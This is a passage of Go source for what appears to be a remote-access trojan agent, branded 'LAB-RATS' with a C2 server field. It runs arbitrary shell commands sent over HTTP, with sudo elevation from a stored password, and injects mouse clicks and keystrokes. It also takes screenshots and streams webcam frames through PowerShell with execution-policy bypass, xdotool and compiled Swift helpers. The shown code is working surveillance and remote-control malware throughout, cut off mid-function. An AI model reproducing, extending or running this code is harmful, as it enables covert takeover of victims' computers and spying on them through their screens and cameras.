        &copy;K4N3CO.LABS 2026 // "The ones who MIND don't matter... The ones who MATTER don't mind..." // Push the Limits
    </div>
<script>
  sessionStorage.removeItem('c2_passcode');
  document.cookie = 'c2_session=; expires=Thu, 01 Jan 1970 00:00:00 UTC; path=/; max-age=0;';
  document.cookie = 'c2_auth_token=; expires=Thu, 01 Jan 1970 00:00:00 UTC; path=/; max-age=0;';
  if (window.history && window.history.replaceState) {
    const cleanUrl = new URL(window.location.href);
    cleanUrl.searchParams.delete('logout');
    window.history.replaceState(null, '', cleanUrl.href);
  }
  let timeLeft = 5;
  const timerEl = document.getElementById('timer');
  const interval = setInterval(function() {
    timeLeft--;
    if (timerEl) timerEl.innerText = timeLeft;
    if (timeLeft <= 0) {
      clearInterval(interval);
      const targetUrl = new URL(window.location.href);
      targetUrl.pathname = targetUrl.pathname.substring(0, targetUrl.pathname.lastIndexOf('/')) + '/terminal';
      targetUrl.searchParams.delete('logout');
      targetUrl.searchParams.set('auth_required', 'true');
      window.location.replace(targetUrl.href);
    }
  }, 1000);
</script>
</body>
</html>`, headerImg)
}

func handleGhostClick(params url.Values, body string) {
	pxStr := params.Get("percentX")
	if pxStr == "" {
		pxStr = params.Get("px")
	}
	if pxStr == "" {
		pxStr = params.Get("x")
	}

	pyStr := params.Get("percentY")
	if pyStr == "" {
		pyStr = params.Get("py")
	}
	if pyStr == "" {
		pyStr = params.Get("y")
	}

	if pxStr == "" || pyStr == "" {
		bodyValues, _ := url.ParseQuery(body)
		if pxStr == "" {
			pxStr = bodyValues.Get("percentX")
		}
		if pxStr == "" {
			pxStr = bodyValues.Get("px")
		}
		if pxStr == "" {
			pxStr = bodyValues.Get("x")
		}

		if pyStr == "" {
			pyStr = bodyValues.Get("percentY")
		}
		if pyStr == "" {
			pyStr = bodyValues.Get("py")
		}
		if pyStr == "" {
			pyStr = bodyValues.Get("y")
		}
	}

	if pxStr == "" || pyStr == "" {
		return
	}

	pxFloat, err1 := strconv.ParseFloat(pxStr, 64)
	pyFloat, err2 := strconv.ParseFloat(pyStr, 64)
	if err1 != nil || err2 != nil {
		return
	}

	px := int(math.Round(pxFloat))
	py := int(math.Round(pyFloat))

	btn := params.Get("btn")
	if btn == "" {
		btn = params.Get("button")
	}
	if btn == "" {
		btn = params.Get("type")
	}

	if btn == "right" {
		dispatchDesktopRightClick(px, py)
	} else {
		dispatchDesktopClick(px, py)
	}
}

func dispatchDesktopClick(px, py int) {
	switch runtime.GOOS {
	case "darwin":
		dispatchNativeMacClick(px, py)

	case "windows":
		psScript := fmt.Sprintf(`
Add-Type -AssemblyName System.Windows.Forms
$screen = [System.Windows.Forms.Screen]::PrimaryScreen.Bounds
$x = [int]($screen.Width * %d / 100)
$y = [int]($screen.Height * %d / 100)
[System.Windows.Forms.Cursor]::Position = New-Object System.Drawing.Point($x, $y)
$signature = '[DllImport("user32.dll")] public static extern void mouse_event(int flags, int dx, int dy, int data, int extra);'
if (-not ([System.Management.Automation.PSTypeName]'Win32Mouse').Type) {
    Add-Type -MemberDefinition $signature -Name "Win32Mouse" -Namespace "Win32"
}
[Win32.Win32Mouse]::mouse_event(2, 0, 0, 0, 0)
[Win32.Win32Mouse]::mouse_event(4, 0, 0, 0, 0)
`, px, py)
		_ = exec.Command("powershell.exe", "-NoProfile", "-ExecutionPolicy", "Bypass", "-Command", psScript).Run()

	case "linux":
		dispatchLinuxClick(px, py, 1)
	}
}

func dispatchDesktopRightClick(px, py int) {
	switch runtime.GOOS {
	case "darwin":
		dispatchNativeMacRightClick(px, py)

	case "windows":
		psScript := fmt.Sprintf(`
Add-Type -AssemblyName System.Windows.Forms
$screen = [System.Windows.Forms.Screen]::PrimaryScreen.Bounds
$x = [int]($screen.Width * %d / 100)
$y = [int]($screen.Height * %d / 100)
[System.Windows.Forms.Cursor]::Position = New-Object System.Drawing.Point($x, $y)
$signature = '[DllImport("user32.dll")] public static extern void mouse_event(int flags, int dx, int dy, int data, int extra);'
if (-not ([System.Management.Automation.PSTypeName]'Win32Mouse').Type) {
    Add-Type -MemberDefinition $signature -Name "Win32Mouse" -Namespace "Win32"
}
[Win32.Win32Mouse]::mouse_event(8, 0, 0, 0, 0)
[Win32.Win32Mouse]::mouse_event(16, 0, 0, 0, 0)
`, px, py)
		_ = exec.Command("powershell.exe", "-NoProfile", "-ExecutionPolicy", "Bypass", "-Command", psScript).Run()

	case "linux":
		dispatchLinuxClick(px, py, 3)
	}
}

func handleGhostMove(params url.Values, body string) {
	dxStr := params.Get("dx")
	dyStr := params.Get("dy")
	dx, _ := strconv.Atoi(dxStr)
	dy, _ := strconv.Atoi(dyStr)
	if dx != 0 || dy != 0 {
		dispatchDesktopMove(dx, dy)
	}
}

func dispatchDesktopMove(dx, dy int) {
	switch runtime.GOOS {
	case "darwin":
		dispatchNativeMacMove(dx, dy)

	case "windows":
		psScript := fmt.Sprintf(`
$signature = '[DllImport("user32.dll")] public static extern void mouse_event(int flags, int dx, int dy, int data, int extra);'
if (-not ([System.Management.Automation.PSTypeName]'Win32Mouse').Type) {
    Add-Type -MemberDefinition $signature -Name "Win32Mouse" -Namespace "Win32"
}
[Win32.Win32Mouse]::mouse_event(0x0001, %d, %d, 0, 0)
`, dx, dy)
		_ = exec.Command("powershell.exe", "-NoProfile", "-ExecutionPolicy", "Bypass", "-Command", psScript).Run()

	case "linux":
		dispatchLinuxMove(dx, dy)
	}
}

func handleGhostScroll(params url.Values, body string) {
	dyStr := params.Get("dy")
	if dyStr == "" {
		dyStr = params.Get("amount")
	}
	dir := params.Get("dir")
	dy := 1
	if dyStr != "" {
		if val, err := strconv.Atoi(dyStr); err == nil {
			if val > 0 {
				dy = 1
			} else if val < 0 {
				dy = -1
			}
		}
	} else if dir == "down" {
		dy = -1
	} else if dir == "up" {
		dy = 1
	}
	dispatchDesktopScroll(dy)
}

func dispatchDesktopScroll(dy int) {
	switch runtime.GOOS {
	case "darwin":
		dispatchNativeMacScroll(dy)

	case "windows":
		psScript := fmt.Sprintf(`
$signature = '[DllImport("user32.dll")] public static extern void mouse_event(int flags, int dx, int dy, int data, int extra);'
if (-not ([System.Management.Automation.PSTypeName]'Win32Mouse').Type) {
    Add-Type -MemberDefinition $signature -Name "Win32Mouse" -Namespace "Win32"
}
[Win32.Win32Mouse]::mouse_event(0x0800, 0, 0, %d, 0)
`, dy*60)
		cmd := exec.Command("powershell.exe", "-NoProfile", "-ExecutionPolicy", "Bypass", "-Command", psScript)
		cmd.Stdout = io.Discard
		cmd.Stderr = io.Discard
		_ = cmd.Run()

	case "linux":
		dispatchLinuxScroll(dy)
	}
}

func handleGhostType(params url.Values, body string) {
	text := params.Get("text")
	if text == "" {
		bodyValues, _ := url.ParseQuery(body)
		text = bodyValues.Get("text")
	}
	if text != "" {
		dispatchDesktopType(text)
	}
}

func dispatchDesktopType(text string) {
	if text == "" {
		return
	}
	switch runtime.GOOS {
	case "darwin":
		escapedText := strings.ReplaceAll(text, "\\", "\\\\")
		escapedText = strings.ReplaceAll(escapedText, "\"", "\\\"")
		appleScript := fmt.Sprintf(`tell application "System Events" to keystroke "%s"`, escapedText)
		_ = exec.Command("/usr/bin/osascript", "-e", appleScript).Run()

	case "windows":
		psScript := fmt.Sprintf(`
Add-Type -AssemblyName System.Windows.Forms
$wshell = New-Object -ComObject WScript.Shell
$wshell.SendKeys('%s')
`, strings.ReplaceAll(text, "'", "''"))
		_ = exec.Command("powershell.exe", "-NoProfile", "-ExecutionPolicy", "Bypass", "-Command", psScript).Run()

	case "linux":
		dispatchLinuxType(text)
	}
}

func getLinuxDisplayEnv() string {
	display := os.Getenv("DISPLAY")
	if display != "" {
		return display
	}
	if _, err := os.Stat("/tmp/.X11-unix/X0"); err == nil {
		return ":0"
	}
	if _, err := os.Stat("/tmp/.X11-unix/X1"); err == nil {
		return ":1"
	}
	return ":0"
}

func dispatchLinuxClick(px, py int, btn int) {
	display := getLinuxDisplayEnv()

	if _, err := exec.LookPath("xdotool"); err == nil {
		cmdStr := fmt.Sprintf("export DISPLAY=%s; eval $(xdotool getdisplaygeometry --shell 2>/dev/null); X=$(( $WIDTH * %d / 100 )); Y=$(( $HEIGHT * %d / 100 )); xdotool mousemove $X $Y click %d", display, px, py, btn)
		cmd := exec.Command("bash", "-c", cmdStr)
		cmd.Env = append(os.Environ(), "DISPLAY="+display)
		cmd.Stdout = io.Discard
		cmd.Stderr = io.Discard
		if err := cmd.Run(); err == nil {
			return
		}
	}

	if _, err := exec.LookPath("ydotool"); err == nil {
		cmdStr := fmt.Sprintf("ydotool mousemove --absolute %d %d click %d", px, py, btn)
		cmd := exec.Command("sh", "-c", cmdStr)
		cmd.Stdout = io.Discard
		cmd.Stderr = io.Discard
		if err := cmd.Run(); err == nil {
			return
		}
	}

	if _, err := exec.LookPath("xte"); err == nil {
		cmdStr := fmt.Sprintf("export DISPLAY=%s; xte 'mousemove %d %d' 'mouseclick %d'", display, px, py, btn)
		cmd := exec.Command("bash", "-c", cmdStr)
		cmd.Env = append(os.Environ(), "DISPLAY="+display)
		cmd.Stdout = io.Discard
		cmd.Stderr = io.Discard
		_ = cmd.Run()
		return
	}
}

func dispatchLinuxMove(dx, dy int) {
	display := getLinuxDisplayEnv()

	if _, err := exec.LookPath("xdotool"); err == nil {
		cmdStr := fmt.Sprintf("export DISPLAY=%s; xdotool mousemove_relative -- %d %d", display, dx, dy)
		cmd := exec.Command("bash", "-c", cmdStr)
		cmd.Env = append(os.Environ(), "DISPLAY="+display)
		cmd.Stdout = io.Discard
		cmd.Stderr = io.Discard
		if err := cmd.Run(); err == nil {
			return
		}
	}

	if _, err := exec.LookPath("ydotool"); err == nil {
		cmdStr := fmt.Sprintf("ydotool mousemove_relative -- %d %d", dx, dy)
		cmd := exec.Command("sh", "-c", cmdStr)
		cmd.Stdout = io.Discard
		cmd.Stderr = io.Discard
		_ = cmd.Run()
		return
	}
}

func dispatchLinuxScroll(dy int) {
	display := getLinuxDisplayEnv()

	btn := "4"
	if dy < 0 {
		btn = "5"
	}

	if _, err := exec.LookPath("xdotool"); err == nil {
		cmdStr := fmt.Sprintf("export DISPLAY=%s; xdotool click %s", display, btn)
		cmd := exec.Command("bash", "-c", cmdStr)
		cmd.Env = append(os.Environ(), "DISPLAY="+display)
		cmd.Stdout = io.Discard
		cmd.Stderr = io.Discard
		if err := cmd.Run(); err == nil {
			return
		}
	}

	if _, err := exec.LookPath("ydotool"); err == nil {
		cmdStr := fmt.Sprintf("ydotool click %s", btn)
		cmd := exec.Command("sh", "-c", cmdStr)
		cmd.Stdout = io.Discard
		cmd.Stderr = io.Discard
		_ = cmd.Run()
		return
	}
}

func dispatchLinuxType(text string) {
	if text == "" {
		return
	}
	display := getLinuxDisplayEnv()

	if _, err := exec.LookPath("xdotool"); err == nil {
		cmd := exec.Command("xdotool", "type", "--clearmodifiers", "--delay", "10", text)
		cmd.Env = append(os.Environ(), "DISPLAY="+display)
		cmd.Stdout = io.Discard
		cmd.Stderr = io.Discard
		if err := cmd.Run(); err == nil {
			return
		}
	}

	if _, err := exec.LookPath("ydotool"); err == nil {
		cmd := exec.Command("ydotool", "type", text)
		cmd.Stdout = io.Discard
		cmd.Stderr = io.Discard
		if err := cmd.Run(); err == nil {
			return
		}
	}

	if _, err := exec.LookPath("xte"); err == nil {
		escaped := strings.ReplaceAll(text, "'", "'\\''")
		cmdStr := fmt.Sprintf("export DISPLAY=%s; xte 'str %s'", display, escaped)
		cmd := exec.Command("bash", "-c", cmdStr)
		cmd.Env = append(os.Environ(), "DISPLAY="+display)
		cmd.Stdout = io.Discard
		cmd.Stderr = io.Discard
		_ = cmd.Run()
		return
	}
}

func verifySudoPassword(pass string) bool {
	if pass == "" {
		return false
	}
	if runtime.GOOS == "windows" || os.Geteuid() == 0 {
		return true
	}
	bashPath := "/bin/bash"
	if _, err := os.Stat(bashPath); err != nil {
		bashPath = "/bin/sh"
	}
	cmdStr := fmt.Sprintf("echo %s | sudo -S -p '' id -u", shellQuote(pass))
	out, err := exec.Command(bashPath, "-c", cmdStr).CombinedOutput()
	if err == nil && strings.TrimSpace(string(out)) == "0" {
		return true
	}
	return false
}

func executeCommand(cmdStr string) string {
	cmdStr = strings.TrimSpace(cmdStr)
	if cmdStr == "" {
		return ""
	}

	sudoMutex.Lock()
	hasRootPass := (currentSudoPass != "")
	sudoMutex.Unlock()

	if (cmdStr == "exit" || cmdStr == "exit root" || cmdStr == "logout" || cmdStr == "exit-root" || cmdStr == "clear-sudo") && hasRootPass {
		sudoMutex.Lock()
		currentSudoPass = ""
		sudoMutex.Unlock()
		return "[ROOT_SESSION_CLOSED] Exited root session. Dropped back to standard user privileges.\n"
	}

	if strings.HasPrefix(cmdStr, "sudo pass ") || strings.HasPrefix(cmdStr, "set-sudo ") {
		pass := strings.TrimSpace(strings.TrimPrefix(strings.TrimPrefix(cmdStr, "sudo pass "), "set-sudo "))
		if verifySudoPassword(pass) {
			sudoMutex.Lock()
			currentSudoPass = pass
			sudoMutex.Unlock()
			return "[ROOT_ELEVATION_SUCCESS] Root credentials verified by OS kernel. Operating in elevated mode (UID 0).\n"
		} else {
			sudoMutex.Lock()
			currentSudoPass = ""
			sudoMutex.Unlock()
			return "[ROOT_ELEVATION_FAILED] Incorrect sudo / root password. OS elevation rejected.\n"
		}
	}

	if cmdStr == "sudo su" || cmdStr == "su" || cmdStr == "sudo -i" {
		if !hasRootPass {
			return "[ROOT_PROMPT_REQUIRED] Sudo password required. Please click 'ELEVATE ROOT (SUDO)' button or run: set-sudo <password>\n"
		}
		return "[ROOT_SESSION_ACTIVE] Elevated root session active. Type 'exit' to exit root session and return to standard user.\n"
	}

	if strings.HasPrefix(cmdStr, "cd ") || cmdStr == "cd" {
		target := strings.TrimSpace(strings.TrimPrefix(cmdStr, "cd"))
		if target == "" {
			if runtime.GOOS == "windows" {
				target = "C:\\"
			} else {
				target = "/"
			}
		}
		err := os.Chdir(target)
		if err != nil {
			return fmt.Sprintf("cd: %v\n", err)
		}
		currentDir, _ = os.Getwd()
		return fmt.Sprintf("[UPLINK] Active path changed to: %s\n", currentDir)
	}

	if cmdStr == "pwd" {
		dir, _ := os.Getwd()
		return dir + "\n"
	}

	if cmdStr == "sysinfo" {
		return getSysInfo()
	}

	var cmd *exec.Cmd
	if runtime.GOOS == "windows" {
		cmd = exec.Command("powershell.exe", "-NoProfile", "-ExecutionPolicy", "Bypass", "-Command", cmdStr)
	} else {
		bashPath := "/bin/bash"
		if _, err := os.Stat(bashPath); err != nil {
			bashPath = "/bin/sh"
		}

		sudoMutex.Lock()
		pass := currentSudoPass
		sudoMutex.Unlock()

		if pass != "" && os.Geteuid() != 0 {
			elevatedCmd := fmt.Sprintf("echo %s | sudo -S -p '' %s -c %s", shellQuote(pass), bashPath, shellQuote(cmdStr))
			cmd = exec.Command(bashPath, "-c", elevatedCmd)
		} else {
			cmd = exec.Command(bashPath, "-c", cmdStr)
		}
	}

	cmd.Dir = currentDir
	var out bytes.Buffer
	cmd.Stdout = &out
	cmd.Stderr = &out

	err := cmd.Run()
	output := out.String()
	if err != nil && output == "" {
		output = fmt.Sprintf("Error: %v\n", err)
	}
	return output
}

func shellQuote(s string) string {
	return "'" + strings.ReplaceAll(s, "'", "'\"'\"'") + "'"
}

func getSysInfo() string {
	hostname, _ := os.Hostname()
	usr, _ := user.Current()
	username := "N/A"
	if usr != nil {
		username = usr.Username
	}

	return fmt.Sprintf(`==================================================
           LAB-RATS CROSS-PLATFORM AGENT
==================================================
Device ID:    %s
OS / Arch:    %s / %s
Hostname:     %s
User:         %s
Local IP:     %s
Working Dir:  %s
C2 Server:    %s
Status:       ONLINE // LINK SECURED
==================================================`, deviceID, runtime.GOOS, runtime.GOARCH, hostname, username, getLocalIP(), currentDir, c2ServerURL)
}

func handleShellExec(params url.Values, reqBody string) string {
	cmdStr := params.Get("cmd")
	if cmdStr == "" {
		values, err := url.ParseQuery(reqBody)
		if err == nil {
			cmdStr = values.Get("cmd")
		}
	}
	if cmdStr == "" {
		cmdStr = reqBody
	}

	output := executeCommand(cmdStr)

	sudoMutex.Lock()
	isRootActive := (currentSudoPass != "") || (os.Geteuid() == 0)
	sudoMutex.Unlock()

	pwd, _ := os.Getwd()

	respMap := map[string]interface{}{
		"success": true,
		"output":  output,
		"pwd":     pwd,
		"isRoot":  isRootActive,
	}

	jsonBytes, err := json.Marshal(respMap)
	if err != nil {
		return `{"success":false,"output":"JSON Marshal Error"}`
	}

	return string(jsonBytes)
}

var (
	desktopFrameMutex      sync.Mutex
	latestDesktopFrame     []byte
	lastDesktopCaptureTime time.Time
)

func captureDesktopScreenshot() []byte {
	desktopFrameMutex.Lock()
	if time.Since(lastDesktopCaptureTime) < 30*time.Millisecond && len(latestDesktopFrame) > 0 {
		data := make([]byte, len(latestDesktopFrame))
		copy(data, latestDesktopFrame)
		desktopFrameMutex.Unlock()
		return data
	}
	desktopFrameMutex.Unlock()

	if runtime.GOOS == "darwin" {
		data := captureNativeMacScreen()
		if len(data) > 0 {
			desktopFrameMutex.Lock()
			latestDesktopFrame = data
			lastDesktopCaptureTime = time.Now()
			desktopFrameMutex.Unlock()
			return data
		}

		tmpFile := filepath.Join(os.TempDir(), "labrats_desktop_screen.jpg")
		cmd := exec.Command("screencapture", "-x", "-t", "jpg", tmpFile)
		_ = cmd.Run()
		data, err := os.ReadFile(tmpFile)
		_ = os.Remove(tmpFile)
		if err == nil && len(data) > 0 {
			desktopFrameMutex.Lock()
			latestDesktopFrame = data
			lastDesktopCaptureTime = time.Now()
			desktopFrameMutex.Unlock()
			return data
		}

		desktopFrameMutex.Lock()
		cachedData := make([]byte, len(latestDesktopFrame))
		copy(cachedData, latestDesktopFrame)
		desktopFrameMutex.Unlock()
		return cachedData
	}

	tmpFile := filepath.Join(os.TempDir(), "labrats_desktop_screen.jpg")
	defer os.Remove(tmpFile)

	var cmd *exec.Cmd

	switch runtime.GOOS {
	case "windows":
		psScript := fmt.Sprintf(`
Add-Type -AssemblyName System.Drawing
Add-Type -AssemblyName System.Windows.Forms
$screen = [System.Windows.Forms.Screen]::PrimaryScreen.Bounds
$bitmap = New-Object System.Drawing.Bitmap($screen.Width, $screen.Height)
$graphics = [System.Drawing.Graphics]::FromImage($bitmap)
$graphics.CopyFromScreen($screen.X, $screen.Y, 0, 0, $bitmap.Size)
$codecs = [System.Drawing.Imaging.ImageCodecInfo]::GetImageEncoders()
$jpegCodec = $null
foreach ($c in $codecs) { if ($c.MimeType -eq 'image/jpeg') { $jpegCodec = $c; break } }
if ($jpegCodec) {
    $ep = New-Object System.Drawing.Imaging.EncoderParameters(1)
    $ep.Param[0] = New-Object System.Drawing.Imaging.EncoderParameter([System.Drawing.Imaging.Encoder]::Quality, 55L)
    $bitmap.Save('%s', $jpegCodec, $ep)
} else {
    $bitmap.Save('%s', [System.Drawing.Imaging.ImageFormat]::Jpeg)
}
$graphics.Dispose()
$bitmap.Dispose()
`, tmpFile, tmpFile)
		cmd = exec.Command("powershell.exe", "-NoProfile", "-ExecutionPolicy", "Bypass", "-Command", psScript)
	case "linux":
		if _, err := exec.LookPath("scrot"); err == nil {
			cmd = exec.Command("scrot", "-z", tmpFile)
		} else if _, err := exec.LookPath("maim"); err == nil {
			cmd = exec.Command("maim", tmpFile)
		} else if _, err := exec.LookPath("import"); err == nil {
			cmd = exec.Command("import", "-window", "root", tmpFile)
		} else if _, err := exec.LookPath("gnome-screenshot"); err == nil {
			cmd = exec.Command("gnome-screenshot", "-f", tmpFile)
		} else if _, err := exec.LookPath("xwd"); err == nil {
			cmd = exec.Command("sh", "-c", fmt.Sprintf("xwd -root | convert xwd:- %s", tmpFile))
		}
	}

	if cmd != nil {
		_ = cmd.Run()
	}

	data, err := os.ReadFile(tmpFile)
	if err == nil && len(data) > 0 {
		desktopFrameMutex.Lock()
		latestDesktopFrame = data
		lastDesktopCaptureTime = time.Now()
		desktopFrameMutex.Unlock()
		return data
	}
	if err == nil && len(data) > 0 {
		desktopFrameMutex.Lock()
		latestDesktopFrame = data
		lastDesktopCaptureTime = time.Now()
		desktopFrameMutex.Unlock()
		return data
	}

	desktopFrameMutex.Lock()
	cachedData := latestDesktopFrame
	desktopFrameMutex.Unlock()
	return cachedData
}

func startWebcamWorker() {
	webcamMutex.Lock()
	defer webcamMutex.Unlock()

	if webcamActive {
		return
	}

	webcamActive = true
	tmpFile := filepath.Join(os.TempDir(), "labrats_desktop_webcam.jpg")

	go func() {
		switch runtime.GOOS {
		case "darwin":
			camBinPath := filepath.Join(os.TempDir(), "labrats_mac_camera")
			swiftFile := filepath.Join(os.TempDir(), "labrats_mac_camera.swift")
			swiftSrc := `
import AVFoundation
import CoreImage

class ContinuousCamera: NSObject, AVCaptureVideoDataOutputSampleBufferDelegate {
    let session = AVCaptureSession()
    let filePath: String
    let context = CIContext()
    let colorSpace = CGColorSpace(name: CGColorSpace.sRGB) ?? CGColorSpaceCreateDeviceRGB()

    init(filePath: String) { self.filePath = filePath }

    func start() {
        if session.canSetSessionPreset(.hd1280x720) {
            session.sessionPreset = .hd1280x720
        } else if session.canSetSessionPreset(.high) {
            session.sessionPreset = .high
        } else {
            session.sessionPreset = .medium
        }
        guard let device = AVCaptureDevice.default(.builtInWideAngleCamera, for: .video, position: .unspecified) ?? AVCaptureDevice.default(for: .video),
              let input = try? AVCaptureDeviceInput(device: device) else { exit(1) }
        if session.canAddInput(input) { session.addInput(input) }

        let output = AVCaptureVideoDataOutput()
        output.alwaysDiscardsLateVideoFrames = true
        output.setSampleBufferDelegate(self, queue: DispatchQueue(label: "cam_queue"))
        if session.canAddOutput(output) { session.addOutput(output) }

        session.startRunning()

        while true {
            RunLoop.current.run(until: Date(timeIntervalSinceNow: 0.1))
        }
    }

    func captureOutput(_ output: AVCaptureOutput, didOutput sampleBuffer: CMSampleBuffer, from connection: AVCaptureConnection) {
        guard let imageBuffer = CMSampleBufferGetImageBuffer(sampleBuffer) else { return }
        let ciImage = CIImage(cvImageBuffer: imageBuffer)
        let options = [CIImageRepresentationOption(rawValue: "kCGImageDestinationLossyCompressionQuality"): 0.85]
        if let jpgData = context.jpegRepresentation(of: ciImage, colorSpace: colorSpace, options: options) {
            try? jpgData.write(to: URL(fileURLWithPath: filePath), options: .atomic)
        }
    }
}

if CommandLine.arguments.count > 1 {
    let stream = ContinuousCamera(filePath: CommandLine.arguments[1])
    stream.start()
}
`
			existingSrc, _ := os.ReadFile(swiftFile)
			if string(existingSrc) != swiftSrc || func() bool { _, err := os.Stat(camBinPath); return err != nil }() {
				_ = os.WriteFile(swiftFile, []byte(swiftSrc), 0644)
				_ = exec.Command("swiftc", "-o", camBinPath, swiftFile).Run()
			}

			webcamCmd = exec.Command(camBinPath, tmpFile)
			_ = webcamCmd.Run()

		case "windows":
			psScript := fmt.Sprintf(`
Add-Type -AssemblyName System.Windows.Forms
$code = @"
using System;
using System.Drawing;
using System.Runtime.InteropServices;
public class WebCam {
    [DllImport("avicap32.dll")] public static extern IntPtr capCreateCaptureWindowA(string name, int style, int x, int y, int width, int height, IntPtr hwndParent, int id);
    [DllImport("user32.dll")] public static extern bool SendMessage(IntPtr hWnd, uint Msg, int wParam, int lParam);
    [DllImport("user32.dll")] public static extern bool SendMessage(IntPtr hWnd, uint Msg, int wParam, string lParam);
    public static void LoopSnap(string file) {
        IntPtr hWnd = capCreateCaptureWindowA("cam", 0, 0, 0, 640, 480, IntPtr.Zero, 0);
        if (hWnd != IntPtr.Zero) {
            SendMessage(hWnd, 0x40a, 0, 0);
            for (int i = 0; i < 300; i++) {
                SendMessage(hWnd, 0x432, 0, 0);
                SendMessage(hWnd, 0x41e, 0, file);
                System.Threading.Thread.Sleep(1000);
            }
            SendMessage(hWnd, 0x40b, 0, 0);
        }
    }
}
"@
Add-Type -TypeDefinition $code -ReferencedAssemblies System.Drawing
[WebCam]::LoopSnap('%s')
`, tmpFile)
			webcamCmd = exec.Command("powershell.exe", "-NoProfile", "-ExecutionPolicy", "Bypass", "-Command", psScript)
			_ = webcamCmd.Run()

		case "linux":
			videoDev := "/dev/video0"
			if _, err := os.Stat("/dev/video0"); err != nil {
				if _, err := os.Stat("/dev/video1"); err == nil {
					videoDev = "/dev/video1"
				}
			}

			if _, err := exec.LookPath("ffmpeg"); err == nil {
				webcamCmd = exec.Command("ffmpeg", "-f", "video4linux2", "-i", videoDev, "-vf", "fps=10,scale=854:480", "-update", "1", "-y", tmpFile)
				_ = webcamCmd.Run()
			} else if _, err := exec.LookPath("fswebcam"); err == nil {
				webcamCmd = exec.Command("fswebcam", "-d", videoDev, "--no-banner", "-r", "854x480", "--jpeg", "80", "-l", "1", tmpFile)
				_ = webcamCmd.Run()
			} else if _, err := exec.LookPath("streamer"); err == nil {
				webcamCmd = exec.Command("streamer", "-c", videoDev, "-s", "854x480", "-o", tmpFile)
				_ = webcamCmd.Run()
			}
		}

		webcamMutex.Lock()
		webcamActive = false
		webcamMutex.Unlock()
	}()
}

func stopWebcamWorker() {
	webcamMutex.Lock()
	defer webcamMutex.Unlock()

	if webcamCmd != nil && webcamCmd.Process != nil {
		_ = webcamCmd.Process.Kill()
	}
	webcamActive = false
	tmpFile := filepath.Join(os.TempDir(), "labrats_desktop_webcam.jpg")
	_ = os.Remove(tmpFile)
}

func captureWebcamSnapshot() []byte {
	tmpFile := filepath.Join(os.TempDir(), "labrats_desktop_webcam.jpg")

	// 1. Read live frame written continuously by webcam background worker (camera light is ON)
	data, err := os.ReadFile(tmpFile)
	if err == nil && len(data) > 0 {
		latestWebcamFrame = data
		lastWebcamCaptureTime = time.Now()
		return data
	}

	// 2. Fast Single Capture Fallback if worker is starting
	var capturedData []byte
	switch runtime.GOOS {
	case "darwin":
		swiftScript := `
import AVFoundation
import CoreImage

class CameraCapturer: NSObject, AVCaptureVideoDataOutputSampleBufferDelegate {
    let session = AVCaptureSession()
    let semaphore = DispatchSemaphore(value: 0)
    let filePath: String
    let context = CIContext()
    let colorSpace = CGColorSpace(name: CGColorSpace.sRGB) ?? CGColorSpaceCreateDeviceRGB()

    init(filePath: String) { self.filePath = filePath }

    func start() {
        if session.canSetSessionPreset(.hd1280x720) {
            session.sessionPreset = .hd1280x720
        } else if session.canSetSessionPreset(.high) {
            session.sessionPreset = .high
        }
        guard let device = AVCaptureDevice.default(.builtInWideAngleCamera, for: .video, position: .front) ?? AVCaptureDevice.default(for: .video) else { exit(1) }
        do {
            let input = try AVCaptureDeviceInput(device: device)
            if session.canAddInput(input) { session.addInput(input) }
            let output = AVCaptureVideoDataOutput()
            output.alwaysDiscardsLateVideoFrames = true
            output.setSampleBufferDelegate(self, queue: DispatchQueue(label: "cam_queue"))
            if session.canAddOutput(output) { session.addOutput(output) }
            session.startRunning()
            _ = semaphore.wait(timeout: .now() + 2.0)
            session.stopRunning()
        } catch { exit(1) }
    }

    func captureOutput(_ output: AVCaptureOutput, didOutput sampleBuffer: CMSampleBuffer, from connection: AVCaptureConnection) {
        guard let imageBuffer = CMSampleBufferGetImageBuffer(sampleBuffer) else { return }
        let ciImage = CIImage(cvImageBuffer: imageBuffer)
        let options = [CIImageRepresentationOption(rawValue: "kCGImageDestinationLossyCompressionQuality"): 0.85]
        if let jpgData = context.jpegRepresentation(of: ciImage, colorSpace: colorSpace, options: options) {
            try? jpgData.write(to: URL(fileURLWithPath: filePath), options: .atomic)
            semaphore.signal()
        }
    }
}

if CommandLine.arguments.count > 1 {
    let capturer = CameraCapturer(filePath: CommandLine.arguments[1])
    capturer.start()
}
`

		cmd := exec.Command("/usr/bin/swift", "-", tmpFile)
		cmd.Stdin = strings.NewReader(swiftScript)
		_ = cmd.Run()

		data, err := os.ReadFile(tmpFile)
		if err == nil && len(data) > 0 {
			capturedData = data
		}

	case "windows":
		psScript := fmt.Sprintf(`
Add-Type -AssemblyName System.Windows.Forms
$code = @"
using System;
using System.Drawing;
using System.Runtime.InteropServices;
public class WebCam {
    [DllImport("avicap32.dll")] public static extern IntPtr capCreateCaptureWindowA(string name, int style, int x, int y, int width, int height, IntPtr hwndParent, int id);
    [DllImport("user32.dll")] public static extern bool SendMessage(IntPtr hWnd, uint Msg, int wParam, int lParam);
    [DllImport("user32.dll")] public static extern bool SendMessage(IntPtr hWnd, uint Msg, int wParam, string lParam);
    public static void SaveSnapshot(string file) {
        IntPtr hWnd = capCreateCaptureWindowA("cam", 0, 0, 0, 640, 480, IntPtr.Zero, 0);
        if (hWnd != IntPtr.Zero) {
            SendMessage(hWnd, 0x40a, 0, 0);
            SendMessage(hWnd, 0x432, 0, 0);
            SendMessage(hWnd, 0x41e, 0, file);
            SendMessage(hWnd, 0x40b, 0, 0);
        }
    }
}
"@
Add-Type -TypeDefinition $code -ReferencedAssemblies System.Drawing
[WebCam]::SaveSnapshot('%s')
`, tmpFile)
		cmd := exec.Command("powershell.exe", "-NoProfile", "-ExecutionPolicy", "Bypass", "-Command", psScript)
		_ = cmd.Run()

		data, err := os.ReadFile(tmpFile)
		if err == nil && len(data) > 0 {
			capturedData = data
		}

	case "linux":
		videoDev := "/dev/video0"
		if _, err := os.Stat("/dev/video0"); err != nil {
			if _, err := os.Stat("/dev/video1"); err == nil {
				videoDev = "/dev/video1"
			}
		}

		var cmd *exec.Cmd
		if _, err := exec.LookPath("ffmpeg"); err == nil {
			cmd = exec.Command("ffmpeg", "-f", "video4linux2", "-i", videoDev, "-vframes", "1", "-y", tmpFile)
		} else if _, err := exec.LookPath("fswebcam"); err == nil {
			cmd = exec.Command("fswebcam", "-d", videoDev, "--no-banner", "-r", "854x480", "--jpeg", "85", "-S", "2", tmpFile)
		} else if _, err := exec.LookPath("streamer"); err == nil {
			cmd = exec.Command("streamer", "-c", videoDev, "-s", "854x480", "-o", tmpFile)
		}
